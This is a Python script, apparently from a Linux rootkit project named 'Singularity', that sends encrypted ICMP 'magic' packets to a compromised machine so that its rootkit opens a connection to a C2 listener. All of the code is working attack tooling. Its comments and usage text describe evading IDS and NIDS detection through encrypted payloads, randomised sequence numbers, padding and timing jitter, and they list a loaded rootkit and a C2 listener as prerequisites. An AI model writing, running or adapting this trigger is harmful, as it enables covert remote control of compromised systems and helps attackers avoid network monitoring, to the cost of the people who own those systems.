#!/usr/bin/env python3
"""ICMP Encrypted Trigger — Singularity v5
Sends ICMP echo seq=1337 with chacha20-encrypted payload.
Payload on wire: [12B nonce][12B ct] where ct = chacha20("SINGTRIG" + ts_low32, TRIGGER_SECRET).
No plaintext signature — IDS-safe. Timestamp window ±30s (anti-replay).

Secret comes from config.mk TRIGGER_SECRET (must match module build).
"""
import socket, struct, sys, time, os, random
try:
    import secrets as _sec
    _randbelow = _sec.randbelow
except ImportError:
    # Python <3.6: secrets not available; use os.urandom for cryptographic randomness
    def _randbelow(n):
        return int.from_bytes(os.urandom(4), 'big') % n

# magic must match the module build (config.mk ICMP_MAGIC_PAYLOAD is the
# single source; override here only for ad-hoc tests)
MAGIC = os.environ.get("ICMP_MAGIC_PAYLOAD", "SINGTRIG").encode()
assert len(MAGIC) == 8, "ICMP_MAGIC_PAYLOAD must be exactly 8 bytes" 
ICMP_ECHO_REQUEST = 8
TS_WINDOW = 30

# Must match config.mk TRIGGER_SECRET (32 bytes)
TRIGGER_SECRET = os.environ.get("TRIGGER_SECRET", "singtrig-dev-secret-32-bytes-ok!").encode()
assert len(TRIGGER_SECRET) == 32, "TRIGGER_SECRET must be exactly 32 bytes"

# seq base is config.mk ICMP_MAGIC_SEQ (default 1337). v8.6 (T2): the
# kernel accepts a WINDOW above the base; we send base + (ts % WINDOW)
# so the on-wire seq varies per packet instead of a constant that any
# NIDS rules on. Must match TRIGGER_SEQ_WINDOW in modules/icmp.c.
MAGIC_SEQ = int(os.environ.get("ICMP_MAGIC_SEQ", "1337"))
SEQ_WINDOW = int(os.environ.get("TRIGGER_SEQ_WINDOW", "256"))


def rotl32(x, n):
    return ((x << n) | (x >> (32 - n))) & 0xffffffff


def chacha_block(state):
    x = list(state)
    def qr(a, b, c, d):
        x[a] = (x[a] + x[b]) & 0xffffffff; x[d] = rotl32(x[d] ^ x[a], 16)
        x[c] = (x[c] + x[d]) & 0xffffffff; x[b] = rotl32(x[b] ^ x[c], 12)
        x[a] = (x[a] + x[b]) & 0xffffffff; x[d] = rotl32(x[d] ^ x[a], 8)
        x[c] = (x[c] + x[d]) & 0xffffffff; x[b] = rotl32(x[b] ^ x[c], 7)
    for _ in range(10):
        qr(0, 4, 8, 12); qr(1, 5, 9, 13); qr(2, 6, 10, 14); qr(3, 7, 11, 15)
        qr(0, 5, 10, 15); qr(1, 6, 11, 12); qr(2, 7, 8, 13); qr(3, 4, 9, 14)
    return [(x[i] + state[i]) & 0xffffffff for i in range(16)]


def chacha20_xor(buf, key, nonce):
    state = [0x61707865, 0x3320646e, 0x79622d32, 0x6b206574]
    state += list(struct.unpack("<8I", key))
    state += [0]
    state += list(struct.unpack("<3I", nonce))
    out = bytearray(buf)
    off = 0
    while off < len(out):
        ks = struct.pack("<16I", *chacha_block(state))
        state[12] = (state[12] + 1) & 0xffffffff
        n = min(64, len(out) - off)
        for i in range(n):
            out[off + i] ^= ks[i]
        off += n
    return bytes(out)


def make_payload():
    nonce = os.urandom(12)
    ts = int(time.time()) & 0xffffffff
    pt = MAGIC + struct.pack(">I", ts)
    ct = chacha20_xor(pt, TRIGGER_SECRET, nonce)
    encrypted = nonce + ct
    # Random padding (16-48 bytes) to vary packet size and defeat
    # fingerprinting on fixed 24-byte ICMP payloads.
    # Kernel hook_icmp_rcv only reads the first 24 bytes (payload_len >= 24).
    padding = os.urandom(random.randint(16, 48))
    return encrypted + padding


def calculate_checksum(data):
    checksum = 0
    for i in range(0, len(data), 2):
        if i + 1 < len(data):
            checksum += (data[i] << 8) + data[i+1]
        else:
            checksum += data[i] << 8
    checksum = (checksum >> 16) + (checksum & 0xffff)
    checksum += (checksum >> 16)
    return ~checksum & 0xffff


def create_icmp_packet(packet_id, sequence):
    payload = make_payload()
    header = struct.pack('!BBHHH', ICMP_ECHO_REQUEST, 0, 0, packet_id, sequence)
    checksum = calculate_checksum(header + payload)
    header = struct.pack('!BBHHH', ICMP_ECHO_REQUEST, 0, checksum, packet_id, sequence)
    return header + payload


def send_magic_trigger(target_ip, count=3, interval=1.0):
    try:
        sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
        sock.settimeout(2)
    except PermissionError:
        print("[!] ERROR: Permission denied")
        print("[!] Run with: sudo {} {}".format(sys.argv[0], target_ip))
        return False

    print("[*] Target: {}".format(target_ip))
    print("[*] Magic sequence: {} (chacha20 payload, no plaintext signature)".format(MAGIC_SEQ))
    print("[*] Sending {} packets with interval of {}s".format(count, interval))
    print()

    success_count = 0
    for i in range(count):
        try:
            # v8.6 (T8): random echo id (time-derived id was a verifiable
            # per-packet fingerprint) and windowed seq (T2).
            pid = random.randint(1, 0xffff)
            seq = MAGIC_SEQ + _randbelow(SEQ_WINDOW)
            packet = create_icmp_packet(pid, seq)
            sock.sendto(packet, (target_ip, 0))
            print("[+] Packet {}/{} sent [{} bytes]".format(i+1, count, len(packet)))
            success_count += 1
            if i < count - 1:
                # v8.6 (T8): jitter the inter-packet interval so the
                # fixed 1.0s burst pattern stops being a timing signature.
                time.sleep(interval * random.uniform(0.8, 1.4))
        except socket.gaierror:
            print("[!] ERROR: Invalid address: {}".format(target_ip))
            sock.close()
            return False
        except socket.error as e:
            print("[!] Error sending packet {}: {}".format(i+1, e))
        except Exception as e:
            print("[!] Error sending packet {}: {}".format(i+1, e))

    sock.close()
    print()
    print("[GG] {}/{} packets sent successfully".format(success_count, count))
    print("[*] Connection should be established within 5-15 seconds")
    print()
    return success_count > 0


def show_usage():
    print("""
Use: sudo {} <TARGET_IP> [OPTIONS]

Arguments:
    TARGET_IP       IP of the machine infected with net_core_helper

Options:
    -c, --count N   Number of packets to send (default: 3)
    -i, --interval  Inter-packet interval in seconds (default: 1.0)
    -s, --seq N     ICMP sequence base (overrides ICMP_MAGIC_SEQ env, default: 1337)
    -h, --help      Show this msg

Payload is chacha20-encrypted (seq + nonce + ciphertext); a plaintext
signature never appears on the wire.

Examples:
    sudo {} 192.168.1.100
    sudo {} 10.0.0.50 -c 5 -i 0.5

Prerequisites:
    1. rootkit loaded on the target machine
    2. listener running on the C2 port (default 8443)
    3. TRIGGER_SECRET / ICMP_MAGIC_SEQ matching the module build
    """.format(sys.argv[0], sys.argv[0], sys.argv[0]))


def main():
    if len(sys.argv) < 2 or '-h' in sys.argv or '--help' in sys.argv:
        show_usage()
        sys.exit(0 if '-h' in sys.argv or '--help' in sys.argv else 1)

    target_ip = sys.argv[1]
    count = 3
    interval = 1.0
    seq_override = None

    i = 2
    while i < len(sys.argv):
        if sys.argv[i] in ['-c', '--count']:
            if i + 1 < len(sys.argv):
                try:
                    count = int(sys.argv[i + 1])
                    i += 2
                    continue
                except ValueError:
                    print("[!] Invalid value for count: {}".format(sys.argv[i + 1]))
                    sys.exit(1)

        if sys.argv[i] in ['-i', '--interval']:
            if i + 1 < len(sys.argv):
                try:
                    interval = float(sys.argv[i + 1])
                    i += 2
                    continue
                except ValueError:
                    print("[!] Invalid value for interval: {}".format(sys.argv[i + 1]))
                    sys.exit(1)
        if sys.argv[i] in ['-s', '--seq']:
            if i + 1 < len(sys.argv):
                try:
                    seq_override = int(sys.argv[i + 1])
                    i += 2
                    continue
                except ValueError:
                    print("[!] Invalid value for seq: {}".format(sys.argv[i + 1]))
                    sys.exit(1)

        print("[!] Unknown option: {}".format(sys.argv[i]))
        sys.exit(1)

    if count < 1 or count > 10:
        print("[!] Count must be between 1 and 10")
        sys.exit(1)

    if interval < 0.1 or interval > 10.0:
        print("[!] Interval must be between 0.1 and 10.0 seconds")
        sys.exit(1)
    if seq_override is not None:
        global MAGIC_SEQ
        MAGIC_SEQ = seq_override


    success = send_magic_trigger(target_ip, count, interval)
    sys.exit(0 if success else 1)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print()
        print("[!] Stopped")
        sys.exit(130)
